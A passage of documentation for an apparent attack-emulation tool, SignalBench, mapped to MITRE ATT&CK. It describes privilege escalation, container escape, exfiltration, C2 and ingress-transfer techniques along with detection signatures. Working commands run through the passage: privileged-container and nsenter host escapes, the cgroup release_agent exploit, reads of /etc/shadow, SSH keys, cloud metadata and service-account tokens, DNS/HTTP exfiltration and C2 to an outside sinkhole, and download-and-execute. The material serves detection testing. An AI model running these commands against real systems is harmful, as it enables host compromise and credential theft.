3. Section 2 - Systemd unit exploitation: when `/etc/systemd/system` is writable, creates a test service, runs `systemctl daemon-reload`, then attempts `systemctl start`. The created service file is tracked for cleanup.
4. Section 3 - Writable cron files: enumerates writable cron files under `/etc/crontab`, `/etc/cron.d`, and `/var/spool/cron`, then creates this run's own `/etc/cron.d/signalbench-<session>` with a `curl http://<sinkhole>/sb-<session> -o /dev/null` job on a schedule that never comes (31 February). No existing cron file is changed.
5. Section 4 - Sudo NOPASSWD exploitation: runs `sudo -n -l` to enumerate permissions, parses NOPASSWD entries, then attempts to execute the safe ones (whoami, id, ls, cat, echo, true, false, pwd) to confirm exploitability.
6. Section 5 - Docker socket exploitation: when `/var/run/docker.sock` is accessible, runs `docker ps` then `docker run --rm alpine echo` to confirm escape capability.
7. Section 6 - Kernel version enumeration: reads `/proc/version` and `uname -r` for vulnerable-kernel matching.

Parameters:
- `log_file`: Path to save the detailed exploitation log
- `suid_scan`: Enable SUID enumeration and GTFOBin invocation (default: true)
- `systemd_exploit`: Attempt writable systemd unit exploitation (default: true)
- `cron_scan`: Enable writable cron enumeration and beacon append (default: true)
- `sudo_exploit`: Attempt NOPASSWD sudo command execution (default: true)
- `docker_exploit`: Attempt Docker socket exploitation (default: true)
- `kernel_check`: Enable kernel version enumeration (default: true)
- `hijack_checks`: Enable LD_PRELOAD writability EXPLOITATION, PATH world-writable scan, and direct /etc/sudoers writability test (default: `true`)

Artefacts:
- Detailed exploitation log (cleaned up automatically after execution)
- Created systemd service file at `/etc/systemd/system/signalbench-test.service` (removed on cleanup with daemon-reload)
- The run's own cron file `/etc/cron.d/signalbench-<session>` (removed on cleanup)
- The `alpine` image, if the run had to pull it (removed on cleanup)

Detection opportunities:
- `sudo` invoked with `-u#-1` or similar negative UID syntax (CVE-2019-14287 PoC fingerprint)
- Suspicious GTFOBin invocations: `find ... -exec /bin/sh -p \;`, `awk 'BEGIN {system(...)}'`, `python -c 'os.execl("/bin/sh", "sh", "-p"...)'`, `perl -e 'exec "/bin/sh", "-p"...'`
- Service file creation under `/etc/systemd/system/` followed by `systemctl daemon-reload` and `systemctl start`
- A new file in `/etc/cron.d` with a `curl` job run as root
- `sudo -n -l` enumeration followed by NOPASSWD command execution
- Direct interaction with `/var/run/docker.sock` via the docker CLI or curl

## PRIVILEGE ESCALATION - Container Escape (T1611)

Container escape techniques detect and simulate methods for breaking out of containerised environments to access the underlying host system. Based on Unit42 research, deepce enumeration capabilities, and MITRE ATT&CK T1611 specifications. These techniques execute real commands to generate EDR/XDR telemetry whilst remaining safe and non-destructive.

They are registered in the privilege_escalation category, so `signalbench category privilege_escalation` selects them; there is no separate container escape category.

### T1611-SOCK - Docker Socket Escape

Description:  
Detects and attempts container escape via exposed Docker socket. When /var/run/docker.sock is mounted inside a container, an attacker can communicate with the Docker daemon to create privileged containers, mount the host filesystem, and execute commands on the host. This technique performs ACTUAL escape exploitation by spawning a privileged container that creates a marker file on the host filesystem.

How it works:
1. Checks for Docker socket at /var/run/docker.sock and alternative locations
2. Executes REAL Docker CLI commands and Docker API calls
3. Enumerates Docker version and configuration
4. Lists running containers, images, and networks on the host
5. Attempts to pull alpine image for escape demonstration
6. SPAWNS A PRIVILEGED CONTAINER that mounts host root and creates a marker file
7. Verifies escape success by checking for marker file creation on host
8. Cleans up spawned container and marker file automatically

Commands Executed:
```bash
docker version                              # Docker version info
docker info                                 # Docker daemon configuration
docker ps -a                                # All containers (running/stopped)
docker images                               # Available images
docker network ls                           # Docker networks
curl --unix-socket /var/run/docker.sock http://localhost/version    # Docker API version
curl --unix-socket /var/run/docker.sock http://localhost/info       # Docker API info
curl --unix-socket /var/run/docker.sock http://localhost/containers/json  # Container list
socat - UNIX-CONNECT:/var/run/docker.sock   # Socket connectivity test
docker pull alpine                          # Pull escape base image
docker run --rm --privileged -v /:/host alpine /bin/sh -c "echo 'SignalBench...' > /host/tmp/signalbench_escape_marker"  # ACTUAL ESCAPE
```

Parameters:
- `socket_path`: Path to Docker socket (default: /var/run/docker.sock)
- `output_dir`: Directory for enumeration output files
- `attempt_pull`: Attempt to pull alpine image via docker pull (default: `true`)
- `attempt_run`: Attempt privileged container run (will likely fail safely) (default: `true`)

Artefacts:
- Docker version JSON file (cleaned up automatically after execution)
- Container list JSON file (cleaned up automatically after execution)
- Escape simulation script (cleaned up automatically after execution)
- Socket escape report (cleaned up automatically after execution)
- Host marker file: /tmp/signalbench_escape_marker (cleaned up automatically)

XDR Detection Signatures:
- docker run --privileged with -v /:/host mount pattern
- Container spawned from within container (nested container creation)
- File creation on host /tmp from container process
- Docker socket API calls from non-daemon processes
- Alpine image pull followed by privileged container execution
- curl/socat connections to Docker socket
- Container creation with full host filesystem mount
- POST /containers/create API calls with privileged config (Unit42)
- POST /containers/{id}/start API calls from container (Unit42)
- DELETE /containers/{id} API calls (container removal)
- Docker API responses containing container IDs
- JSON body with "Privileged":true, "Binds":["/:/host"] patterns

Host Access Verification:
After spawning the privileged container, this technique runs
`docker run --rm -v /:/host:ro alpine cat /host/etc/shadow` (15 s
timeout) and inspects the output for a line starting with `root:`. On
success it logs `[T1611-SOCK] [VERIFIED] ...` followed by
`[T1611-SOCK] [CRITICAL] Host filesystem access VERIFIED: ...`. If the
sibling-container marker was never created or `attempt_run=false`, an
explicit `[T1611-SOCK] [UNVERIFIED] ...` line is emitted instead so
every run carries a marker. Detection engineers should grep for
`[CRITICAL] Host filesystem access VERIFIED` as the highest-confidence
post-escape signal.

### T1611-PRIV - Privileged Container Escape

Description:  
Detects privileged container configurations that enable host escape. Executes capability enumeration, device discovery, and mount operations to generate telemetry. When namespace escape succeeds, CREATES A MARKER FILE ON THE HOST FILESYSTEM to prove host access.

How it works:
1. Parses capabilities from /proc/self/status
2. Executes commands for capability and device enumeration
3. Attempts mount operations requiring elevated privileges
4. Enumerates block devices and namespace information
5. Tests namespace escape via nsenter --target 1 --all
6. ON SUCCESS: Creates marker file /tmp/signalbench_priv_escape_marker on host via nsenter
7. Cleans up marker file automatically via nsenter during cleanup

Commands Executed:
```bash
capsh --print                               # Capability enumeration
lsblk                                       # Block device listing
fdisk -l                                    # Disk partition information
blkid                                       # Block device attributes
mount -t tmpfs tmpfs /tmp/signalbench_priv_escape_<random>/mnt_test  # tmpfs mount attempt
mount --bind / /tmp/signalbench_priv_escape_<random>/mnt_test  # Bind mount attempt
nsenter --target 1 --mount -- ls /          # Namespace escape attempt
nsenter --target 1 --uts -- hostname        # UTS namespace probe
nsenter --target 1 --pid -- ps              # PID namespace probe
nsenter --target 1 --all -- /bin/sh -c "echo 'SignalBench...' > /tmp/signalbench_priv_escape_marker"  # ACTUAL HOST ACCESS
```

Parameters:
- `output_dir`: Directory for capability enumeration output
- `test_mount`: Attempt test mount operations (requires CAP_SYS_ADMIN) (default: `true`)
- `test_nsenter`: Attempt nsenter into host namespaces (default: `true`)

Artefacts:
- Capabilities dump file (cleaned up automatically after execution)
- Block devices enumeration (cleaned up automatically after execution)
- Mount test results (cleaned up automatically after execution)
- Privileged escape report (cleaned up automatically after execution)
- Host marker file: /tmp/signalbench_priv_escape_marker (cleaned up automatically via nsenter)

XDR Detection Signatures:
- nsenter --target 1 --all with command execution
- File creation on host filesystem via namespace escape
- capsh --print capability enumeration from containers
- lsblk/fdisk/blkid device discovery commands
- mount --bind and mount -t tmpfs attempts
- Process targeting PID 1 from container
- CAP_SYS_ADMIN + CAP_SYS_PTRACE usage patterns

Host Access Verification:
After the nsenter marker write, this technique runs
`nsenter --target 1 --mount --pid -- cat /proc/1/comm` (10 s timeout) and
requires the trimmed value to match a known host init binary
(`systemd`, `init`, `upstart`, `openrc`, `sysvinit`, `launchd`). A
non-empty cmdline alone is not enough -- the container's own PID 1
cmdline is also non-empty, so the check would otherwise false-positive.
A matching host init name proves nsenter actually entered the host PID
namespace. On success it logs `[T1611-PRIV] [VERIFIED] ...`, followed in a
container by `[T1611-PRIV] [CRITICAL] Host PID namespace access VERIFIED: ...`
(on a plain host there is nothing to escape from); on
failure it logs `[T1611-PRIV] [UNVERIFIED] ...`.

### T1611-MOUNT - Sensitive Mount Escape

Description:  
Detects sensitive host filesystem mounts that enable container escape. Executes mount enumeration, file access attempts, and write tests to generate telemetry. When host filesystem is accessible, PERFORMS CHROOT ESCAPE to create marker file on host.

How it works:
1. Enumerates all mount points
2. Attempts to read sensitive files from mounted paths
3. Tests write access to mounted filesystems
4. Identifies Docker socket and sensitive host path mounts
5. CHROOTS INTO HOST FILESYSTEM to prove full host access
6. Creates marker file /tmp/signalbench_mount_escape_marker on host via chroot
7. Cleans up marker file automatically via chroot during cleanup

Commands Executed:
```bash
findmnt -l                                  # List all mount points
df -h                                       # Filesystem disk usage
cat /etc/shadow                             # Read shadow file (if accessible)
cat /etc/sudoers                            # Read sudoers file
cat /root/.ssh/id_rsa                       # Read SSH private key
cat /root/.ssh/authorized_keys              # Read SSH authorized keys
ls -la /hostfs/                             # List host filesystem mount
ls -la /host/                               # List alternative host mount
touch /etc/signalbench_test                 # Write test (also in /root, /var and /tmp)
mount --bind / /tmp/signalbench_mount_escape_<random>/bind_test  # Bind mount host root
chroot /host /bin/sh -c "echo 'SignalBench...' > /tmp/signalbench_mount_escape_marker"  # ACTUAL HOST CHROOT
```

Parameters:
- `output_dir`: Directory for mount enumeration output
- `test_read`: Attempt to read sensitive files from mounted paths (default: `true`)
- `test_write`: Test write access to mounted paths (default: `true`)

Artefacts:
- Mount points dump file (cleaned up automatically after execution)
- Sensitive file read results (cleaned up automatically after execution)
- Mount escape report (cleaned up automatically after execution)
- Host marker file: /tmp/signalbench_mount_escape_marker (cleaned up automatically via chroot)

XDR Detection Signatures:
- chroot command execution from container
- File creation in host /tmp via chroot escape
- findmnt and df -h mount enumeration
- cat commands targeting /etc/shadow, /etc/sudoers
- Access to SSH keys in /root/.ssh/
- Write attempts to host-mounted paths (/host, /hostfs)
- mount --bind attempts from containers
- Sensitive file access patterns from container processes
- `ln -s` attempts in /var/log to / and /etc/shadow (K8s escape, Unit42). They are issued against a name already taken, so no link is made: a real one was followed by whatever reads /var/log as root (kubelet's /logs, a log shipper)
- touch tests on /var/log for write access checks
- find -type l enumeration of symlinks in log paths
- K8s hostPath log volume symlink manipulation

Host Access Verification:
After each chroot marker write, this technique reads the container's
own `/etc/machine-id` directly, then runs
`chroot <bind_target> /bin/cat /etc/machine-id` and
`chroot /host /bin/cat /etc/machine-id` (10 s timeout each) and
requires the chroot-side value to be non-empty AND different from the
container's machine-id. The machine-id is a per-installation
identifier, so a different value proves the chroot landed on a
genuinely separate filesystem (the host root); equal values mean we
chrooted into our own root and nothing was actually escaped. A simple
`uname -a` check is insufficient because `/bin/uname` is not host-only
and non-empty output does not establish host context. Each successful
read logs `[T1611-MOUNT] [VERIFIED] ...` followed by
`[T1611-MOUNT] [CRITICAL] Host filesystem access VERIFIED: ...`;
failures log `[T1611-MOUNT] [UNVERIFIED] ...` with both machine-ids in
the evidence.

### T1611-CGROUP - cgroup Release Agent Escape

Description:  
Detects and exploits container escape via cgroup release_agent mechanism (CVE-2022-0492). EXECUTES ACTUAL RELEASE_AGENT SCRIPT on host by mounting cgroup, writing executable payload to release_agent, and triggering via cgroup.procs.

How it works:
1. Checks for CAP_SYS_ADMIN capability
2. Mounts cgroup filesystem inside container
3. Creates new cgroup and enables notify_on_release
4. CREATES ACTUAL PAYLOAD SCRIPT that writes marker file on host
5. Writes payload path to release_agent. In a container the path written is `/signalbench_cgroup_escape_payload.sh`, which does not exist on the host: the kernel looks it up there, and any path another user of the host could create first would run as root
6. TRIGGERS RELEASE_AGENT by writing process to cgroup.procs and exiting
7. Verifies escape success by checking for marker file creation
8. Cleans up marker file and payload automatically

Commands Executed:
```bash
cat /proc/self/cgroup                       # Current cgroup membership
cat /proc/self/mountinfo                    # Mount namespace info
mount | grep cgroup                         # Existing cgroup mounts
# D is the run's private directory, /tmp/signalbench_cgroup_escape_<random>
mount -t cgroup -o rdma cgroup $D/cgrp      # Mount cgroup
mkdir $D/cgrp/x                             # Create cgroup directory
echo 1 > $D/cgrp/x/notify_on_release        # Enable notification
cat $D/cgrp/release_agent                   # Read release_agent
chmod +x $D/cgroup_escape_payload.sh        # Make payload executable
echo $D/cgroup_escape_payload.sh > $D/cgrp/release_agent     # On a host; in a container the path of step 5
sh -c 'echo $$ > .../cgroup.procs && exit 0'                 # TRIGGER RELEASE_AGENT
```

Parameters:
- `output_dir`: Directory for cgroup escape simulation output
- `simulate_payload`: Create payload script (EXECUTED when escape succeeds) (default: `true`)
- `attempt_cgroup_mount`: Attempt to mount cgroup filesystem (default: `true`)

Artefacts:
- cgroup enumeration files (cleaned up automatically after execution)
- Escape payload script (cleaned up automatically after execution)
- cgroup escape report (cleaned up automatically after execution)
- Host marker file: /tmp/signalbench_cgroup_escape_marker (cleaned up automatically)

XDR Detection Signatures:
- mount -t cgroup from container process
- Writes to release_agent files from container
- chmod +x on scripts in container /tmp
- echo to notify_on_release enabling cgroup notifications
- cgroup.procs writes triggering release_agent execution
- CVE-2022-0492 exploitation sequence detection
- Script execution on host triggered by cgroup release
- File creation in host /tmp from release_agent
- mkdir in cgroup hierarchies from container
- cat /etc/mtab for host overlay path discovery (Unit42)
- cat /proc/self/mountinfo for mount namespace info (Unit42)
- Parsing of overlay upperdir paths to find host filesystem
- Host path discovery via overlay2 storage driver paths

Host Access Verification:
After triggering release_agent, this technique polls
`/tmp/signalbench_cgroup_escape_marker` for up to 10 seconds (500 ms
interval). On detection it logs `[T1611-CGROUP] [VERIFIED] ...`
followed by `[T1611-CGROUP] [CRITICAL] Host filesystem access
VERIFIED: ...`; on timeout it logs `[T1611-CGROUP] [UNVERIFIED] marker
not observed within 10s`. If preconditions for the trigger phase were
not met (CAP_SYS_ADMIN missing, mount blocked, or
`attempt_cgroup_mount=false`), an explicit
`[T1611-CGROUP] [UNVERIFIED] release_agent verification phase not
reached (...)` line is emitted at the end of the technique so every
run carries a marker.

### T1611-MODULE - Kernel Module Escape

Description:  
Detects container escape potential via kernel module loading (CAP_SYS_MODULE). Executes module enumeration and ATTEMPTS TO LOAD SUSPICIOUS FAKE MODULES to generate XDR telemetry. modprobe commands for non-existent modules fail safely but trigger security alerts.

How it works:
1. Checks for CAP_SYS_MODULE capability
2. Executes module enumeration commands
3. ATTEMPTS modprobe for fake suspicious modules (signalbench_rootkit, signalbench_backdoor, signalbench_keylogger)
4. Module loading FAILS SAFELY (modules do not exist) but generates security telemetry. `modprobe --show-depends <name>` is asked first: a name this machine does have a module for (`rootkit` on a machine kept for samples) is not loaded
5. Identifies security modules and available module tools

Commands Executed:
```bash
lsmod                                       # List loaded modules
modinfo ip_tables                           # Module information
cat /proc/modules                           # Kernel module information
ls -la /lib/modules/$(uname -r)/            # Available kernel modules
modprobe --show-depends vfat                # Show module dependencies (read-only, safe)
head -50 /proc/kallsyms                     # Kernel symbol table sample
modprobe signalbench_rootkit                # ATTEMPT SUSPICIOUS MODULE LOAD (fails safely)
modprobe signalbench_backdoor               # ATTEMPT SUSPICIOUS MODULE LOAD (fails safely)
modprobe signalbench_keylogger              # ATTEMPT SUSPICIOUS MODULE LOAD (fails safely)
modprobe rootkit                            # ATTEMPT SUSPICIOUS MODULE LOAD (fails safely)
```
Note: modprobe attempts for fake modules ALWAYS FAIL (modules do not exist) but generate
valuable XDR telemetry for detecting malicious module loading attempts. The suspicious
module names (rootkit, backdoor, keylogger) should trigger security alerts.

Parameters:
- `output_dir`: Directory for kernel module escape simulation output
- `enumerate_modules`: Enumerate currently loaded kernel modules (default: `true`)
- `test_insmod`: Attempt suspicious module loading (generates telemetry, always fails safely) (default: `true`)

Artefacts:
- Loaded modules list (cleaned up automatically after execution)
- Simulated rootkit source code (cleaned up automatically after execution)
- Module escape report (cleaned up automatically after execution)

XDR Detection Signatures:
- modprobe commands with suspicious module names (rootkit, backdoor, keylogger)
- Module loading attempts from container processes
- lsmod and modinfo enumeration from containers
- Access to /lib/modules/ directory from container
- /proc/modules access patterns
- /proc/kallsyms access (kernel symbol enumeration)
- CAP_SYS_MODULE capability checks
- insmod/modprobe execution from non-root namespaces

### T1611-RECON - Container Environment Reconnaissance

Description:  
Comprehensive container environment enumeration inspired by deepce. Executes DNS queries, cloud metadata access, credential hunting, and network scanning to generate telemetry.

How it works:
1. Detects container runtime and environment
2. Performs DNS lookups and network reconnaissance
3. Accesses cloud metadata endpoints
4. Hunts for credentials in environment variables and files

Commands Executed:
```bash
dig +short kubernetes.default.svc.cluster.local  # Kubernetes DNS lookup
nslookup kubernetes.default                 # Alternative DNS lookup
curl -s http://169.254.169.254/latest/meta-data/  # AWS metadata endpoint
curl -s http://169.254.169.254/computeMetadata/v1/  # GCP metadata endpoint
curl -s http://169.254.169.254/metadata/instance  # Azure metadata endpoint
env | grep -iE "(PASSWORD|SECRET|TOKEN|KEY|API|CREDENTIAL)"  # Credential hunt
cat /var/run/secrets/kubernetes.io/serviceaccount/token  # K8s service account token
cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt  # K8s CA certificate
nc -zv $(ip route | grep default | awk '{print $3}') 22 2375 10250  # Gateway port scan
cat ~/.aws/credentials                      # AWS credentials file
cat ~/.docker/config.json                   # Docker config
```

Parameters:
- `output_dir`: Directory for reconnaissance output
- `scan_gateway`: Scan host gateway for common services (default: `true`)
- `credential_hunt`: Search for credentials in environment and files (default: `true`)
- `dns_enum`: Perform DNS enumeration with dig/nslookup (default: `true`)

Artefacts:
- Environment variables dump (redacted) (cleaned up automatically after execution)
- DNS lookup results (cleaned up automatically after execution)
- Cloud metadata responses (cleaned up automatically after execution)
- Reconnaissance report (cleaned up automatically after execution)

XDR Detection Signatures:
- dig/nslookup DNS queries for Kubernetes services
- curl requests to 169.254.169.254 metadata endpoints
- env | grep patterns for credential hunting
- Access to Kubernetes service account tokens
- Port scanning of gateway IP addresses
- Access to credential files (.aws, .docker)
- ls -la /.dockerenv container detection (deepce)
- cat /proc/1/cgroup for container ID extraction (deepce)
- grep 'overlay|aufs' /proc/self/mountinfo (deepce)
- cat /proc/self/status | grep Cap capability check (deepce)
- ls -la /proc/1/ns/ namespace enumeration (deepce)
- grep Seccomp /proc/self/status security check (deepce)
- cat /proc/self/attr/current AppArmor profile check (deepce)
- which docker crictl kubectl ctr tool discovery (deepce)
- /var/run/docker.sock socket presence checks (deepce)
- /dev/sda block device access detection (deepce)

### T1611-PIDNS - Host PID Namespace Escape

Description:  
Detects container escape potential via shared host PID namespace (--pid=host). Executes process enumeration, ptrace attempts, and namespace escape commands. When escape succeeds, CREATES MARKER FILE ON HOST via nsenter.

How it works:
1. Checks for CAP_SYS_PTRACE capability
2. Executes process enumeration commands
3. Attempts ptrace operations against host processes
4. Tests namespace escape via nsenter --target 1 --all
5. ON SUCCESS: Creates marker file /tmp/signalbench_pidns_escape_marker on host via nsenter
6. Cleans up marker file automatically via nsenter during cleanup

Commands Executed:
```bash
ps aux                                      # Full process listing
cat /proc/1/cmdline                         # PID 1 command line
ls -la /proc/1                              # PID 1 directory listing
readlink /proc/1/ns/pid                     # PID 1 namespace
readlink /proc/self/ns/pid                  # Current PID namespace
pstree -p                                   # Process tree with PIDs
cat /proc/1/status                          # PID 1 status information
timeout 1 strace -p 1                       # Attempt to trace PID 1
timeout 2 gdb -p 1 -batch -ex quit          # Attempt to debug PID 1
nsenter --target 1 --all -- id              # Namespace escape attempt
nsenter --target 1 --all -- /bin/sh -c "echo 'SignalBench...' > /tmp/signalbench_pidns_escape_marker"  # ACTUAL HOST ACCESS
cat /proc/1/environ                         # PID 1 environment variables
```

Parameters:
- `output_dir`: Directory for PID namespace escape simulation output
- `enumerate_processes`: Enumerate visible processes to detect host PID namespace (default: `true`)
- `test_ptrace`: Attempt ptrace operations against host processes (default: `true`)

Artefacts:
- Process list dump (cleaned up automatically after execution)
- PID 1 information files (cleaned up automatically after execution)
- Ptrace escape commands (cleaned up automatically after execution)
- PID namespace escape report (cleaned up automatically after execution)
- Host marker file: /tmp/signalbench_pidns_escape_marker (cleaned up automatically via nsenter)

XDR Detection Signatures:
- nsenter --target 1 --all with command execution
- File creation on host via namespace escape
- ps aux and pstree commands from containers
- Access to /proc/1/ files (cmdline, status, environ)
- strace -p 1 and gdb -p 1 ptrace attempts
- readlink on /proc/*/ns/pid namespace files
- Containers started with --pid=host flag
- CAP_SYS_PTRACE capability usage from container

Host Access Verification:
A naive comparison of `readlink /proc/1/ns/pid` and `readlink
/proc/self/ns/pid` from inside the container is unsound: in a normal
container both calls return the container's PID namespace, and in a
`--pid=host` container both calls return the host's PID namespace, so the
two values always match. Instead this technique verifies against a host
baseline by reading `/proc/1/comm` and `/proc/1/cmdline` and comparing
them to known host init names (`systemd`, `init`, `upstart`, `openrc`,
`sysvinit`, `launchd`) and host init paths (`/sbin/init`,
`/lib/systemd/systemd`, `/usr/lib/systemd/systemd`, `/usr/sbin/init`),
combined with a count of numeric `/proc` entries (visible PIDs).
Verification requires both signals: an init-style PID 1 AND visible PID
count above 50 (the typical container ceiling). On success it logs
`[T1611-PIDNS] [VERIFIED] ...`, followed in a container by
`[T1611-PIDNS] [CRITICAL] Host PID namespace access VERIFIED: ...`; otherwise it logs
`[T1611-PIDNS] [UNVERIFIED] ...` with the observed signals.

### T1611-SUID - SUID Privilege Escalation Escape

Description:  
Detects container escape potential via SUID binary manipulation on shared directories. When a host directory is mounted into a container with write access, setting the SUID bit on executables can lead to privilege escalation on the host when executed by host users.

How it works:
1. Checks if running as root (required to set SUID bit)
2. Checks for same user namespace as host (required for SUID to work on host)
3. Creates test SUID binary in output directory
4. SETS SUID BIT using chmod u+s and chmod 4755
5. Enumerates existing SUID and SGID binaries on system
6. Tests SUID bit manipulation on shared mount points whose top directory only root can write to
7. Identifies common dangerous SUID binaries
8. Checks mount options for nosuid restrictions

Commands Executed:
```bash
id                                          # Check current user/permissions
readlink /proc/self/ns/user                 # Self user namespace
readlink /proc/1/ns/user                    # Host user namespace (same = escape possible)
# D is the run's private directory, /tmp/signalbench_suid_escape_<random>
chmod +x $D/signalbench_suid_test           # Make test script executable
chmod u+s $D/signalbench_suid_test          # SET SUID BIT (escape vector)
chmod 4755 $D/signalbench_suid_test         # If the first one failed
ls -la $D                                   # Verify SUID bit with -rws pattern
stat $D/signalbench_suid_test               # Detailed file permissions
find /usr -perm -4000 2>/dev/null | head -20  # Enumerate existing SUID binaries
find /usr -perm -2000 2>/dev/null | head -10  # Enumerate existing SGID binaries
mount | grep nosuid                         # Check nosuid mount restrictions
chmod u+s /shared_mount/signalbench_suid_shared_test  # SUID on shared directory (ACTUAL ESCAPE)
```

Parameters:
- `output_dir`: Directory for SUID escape simulation output (default: /tmp/signalbench_suid_escape)
- `test_shared_dirs`: Attempt SUID manipulation on detected shared mount points (default: `true`)

Artefacts:
- SUID test binary (cleaned up automatically after execution)
- SUID enumeration results (cleaned up automatically after execution)
- SUID escape report (cleaned up automatically after execution)

XDR Detection Signatures:
- chmod u+s or chmod 4755 commands from container
- SUID bit modifications on files in shared directories
- find -perm -4000 SUID binary enumeration
- find -perm -2000 SGID binary enumeration
- readlink /proc/*/ns/user namespace comparison
- File permission changes (setuid/setgid) on mount points
- Container processes modifying file permissions to include 's' bit
- Dangerous SUID binaries (python, bash, find, vim, nmap, etc.)

## EXFILTRATION Techniques

### T1048 - Exfiltration Over Alternative Protocol

Description:  
Executes REAL data exfiltration of synthetic data over DNS, ICMP or HTTP. The traffic leaves the host.

How it works:
1. Creates a file with simulated sensitive data for exfiltration
2. DNS (default): encodes it into subdomain labels and sends native A queries for `<data>.t1048.signalbench.sigre.xyz` over UDP straight to the sinkhole's port 53 (the address `sinkhole.signalbench.sigre.xyz` resolves to, fallback 198.135.184.22), not through the host's resolver
3. ICMP: hex-encodes it into the payloads of `ping -p` to `target`
4. HTTP: base64-encodes it into the query string of `curl` requests to `target`
5. Logs what was sent and what was answered. The result is `PARTIAL` when some of it could not be sent and `FAILED` when none could

Parameters:
- `protocol`: Protocol to use for exfiltration: dns (default), icmp or http
- `data_file`: Path to save simulated data to be exfiltrated
- `log_file`: Path to save exfiltration log
- `target`: Target for exfiltration (domain for DNS, IP for ICMP, URL for HTTP). DNS default: `t1048.signalbench.sigre.xyz` (GoCortex-controlled exfil sink)

Artefacts:
- Exfiltration data file (cleaned up automatically after execution)
- Exfiltration log file (cleaned up automatically after execution)

Detection opportunities:
- Unusual DNS queries with encoded data in subdomains
- ICMP packets with custom data payloads
- HTTP requests with encoded data in parameters
- High volume of network traffic using a single protocol

### T1567.002-SP - Exfiltration to SharePoint/OneDrive (Chunked Upload)

Description:  
Simulates data exfiltration via the Microsoft SharePoint REST chunked-upload API, generating CASB and DLP telemetry consistent with a threat actor staging data to a cloud storage tenant.

How it works:
1. Resolves the sinkhole IP from `sinkhole.signalbench.sigre.xyz`
2. Generates a random 8-hex tenant ID and builds two synthetic *.sharepoint.com hostnames: `signalbench-<8hex>.sharepoint.com` (corporate tenant) and `signalbench-<8hex>-my.sharepoint.com` (OneDrive for Business)
3. Configures the HTTP client to resolve both hostnames to the sinkhole IP (SNI carries the legitimate-looking *.sharepoint.com hostname; traffic routes safely to the sinkhole, never through a proxy set in the environment)
4. Runs two back-to-back 5-request upload sessions -- one per hostname:
   - POST `/_api/v2.0/drives/root/items/root:/<filename>:/createUploadSession` with JSON body
   - Three PUT `/_api/v2.0/drives/root/tempUpload/<session_id>` with 32 KB `application/octet-stream` bodies and `Content-Range` headers
   - Final PUT with the last 32 KB chunk and finalise flag
5. Each session uses a Microsoft Office User-Agent and a synthetic Bearer JWT; the token payload contains `"appid":"signalbench-t1567"` in plain base64 so it is recognisable in logs
6. Writes a session log to `/tmp/signalbench_t1567_sp.log`
7. Total traffic: 10 HTTPS requests, ~256 KB pseudo-binary payload. Fewer answered is `PARTIAL`, none is `FAILED`

Parameters:
- None (sinkhole IP and tenant hostnames are generated at runtime)

Artefacts:
- Session log at `/tmp/signalbench_t1567_sp.log` (cleaned up automatically)

Detection opportunities:
- CASB alert: SharePoint REST API chunked upload to an unrecognised tenant subdomain (`signalbench-*.sharepoint.com`)
- DLP alert: `application/octet-stream` PUT sequence with a synthetic bearer token
- Network: SNI hostname `*.sharepoint.com` resolving to an unexpected IP address
- EDR: `createUploadSession` and `tempUpload` URI patterns in HTTP logs from a non-browser process

## COMMAND_AND_CONTROL Techniques

### T1095 - Non-Application Layer Protocol

Description:  
Executes actual command and control communications using non-application layer protocols (TCP, UDP, ICMP).

How it works:
1. Writes the C2 commands it is about to send to a file
2. TCP and UDP: sends each command to `target`:`port` from a native socket (no netcat), and logs how many bytes went out and what came back
3. ICMP: sends each command hex-encoded in the payload of a `ping -p`
4. Reports `PARTIAL` when some of them could not be sent and `FAILED` when none could
5. Runs its own fixed, read-only commands locally, as an implant would, and logs their first lines
6. By default the target is the sinkhole (`sinkhole.signalbench.sigre.xyz`, fallback 198.135.184.22): the traffic leaves the host

Parameters:
- `protocol`: Protocol to use: tcp (default), udp or icmp
- `target`: Target IP address (default: the sinkhole's)
- `port`: Target port for TCP and UDP (default: 4444)
- `log_file`: Path to save C2 simulation log
- `command_file`: Path to save C2 commands

Artefacts:
- C2 command file (cleaned up automatically after execution)
- C2 simulation log file (cleaned up automatically after execution)

Detection opportunities:
- Unusual protocol usage patterns
- Base64 or hex-encoded data in network traffic
- Regular beaconing or communication intervals
- Communication with unusual or suspicious external endpoints
- Outbound TCP or UDP to port 4444 from a process that is no known client; `ping -p` with a changing pattern

### T1205 - Traffic Signalling - Port Knocking

Description:  
Installs iptables LOG rules to flag inbound SYN packets on a defined knock-port sequence, then sends the outbound knock sequence to the sinkhole. Both the receive-side ruleset and the offensive traffic pattern are produced so detection rules on either side can be exercised.

How it works:
1. Validates the network interface and captures the current INPUT chain rule count for cleanup baseline
2. Installs iptables LOG rules with a `PORT_KNOCK[<port>]:` prefix on each port in the knock sequence (defaults: 1337, 31337, 8080) so SYN packets to these ports appear in syslog with that marker
3. Resolves the sinkhole IP and sends the outbound knock sequence: a TCP connect probe to each port in order, paced at 250ms apart so the sequence is recognisable as port knocking rather than a parallel scan. Prefers `nc -z -w 1 <ip> <port>` so the `nc` binary name appears in argv (the canonical port-knock fingerprint); falls back to a direct Tokio TCP connect when `nc` is not on PATH.
4. Logs both the rule installation status and the outbound knock results to the technique log
5. Cleanup removes the installed iptables rules

Parameters:
- `interface`: Network interface to validate (default: eth0)
- `knock_ports`: Comma-separated port knock sequence (default: 1337,31337,8080). 22 is refused: the knocks go to the sinkhole, whose port 22 is its host's own SSH
- `log_file`: Path to save the technique log (default: /tmp/signalbench_port_knocking.log)

Artefacts:
- Installed iptables LOG rules, tracked per port and removed on cleanup
- Technique log at `/tmp/signalbench_port_knocking.log` (cleaned up automatically)

Detection opportunities:
- `iptables -A INPUT ... -j LOG --log-prefix 'PORT_KNOCK[...]'` invocations
- Outbound TCP SYN bursts to a fixed port sequence at sub-second pacing (port-knock client signature)
- `nc -z` invocations against multiple ports in rapid succession to the same host
- Syslog entries with the `PORT_KNOCK[<port>]:` prefix when inbound SYN packets land on monitored ports

### T1105 - Ingress Tool Transfer

Description:  
Downloads actual test files from external sources and attempts to execute them to test EDR/AV detection capabilities.

How it works:
1. Downloads the file at `url` with curl (`-f`: an HTTP error page is a failed download)
2. Downloads include publicly available test files designed for security testing
3. If that very download succeeded, makes the file executable and runs it for at most 5 seconds; if it failed, nothing is executed and the run is `FAILED`
4. Creates detailed logs of download operations and execution attempts
5. Default source is the Palo Alto Networks test file URL

Parameters:
- `url`: URL to download the malicious file from (default: `https://wildfire.paloaltonetworks.com/publicapi/test/elf`)
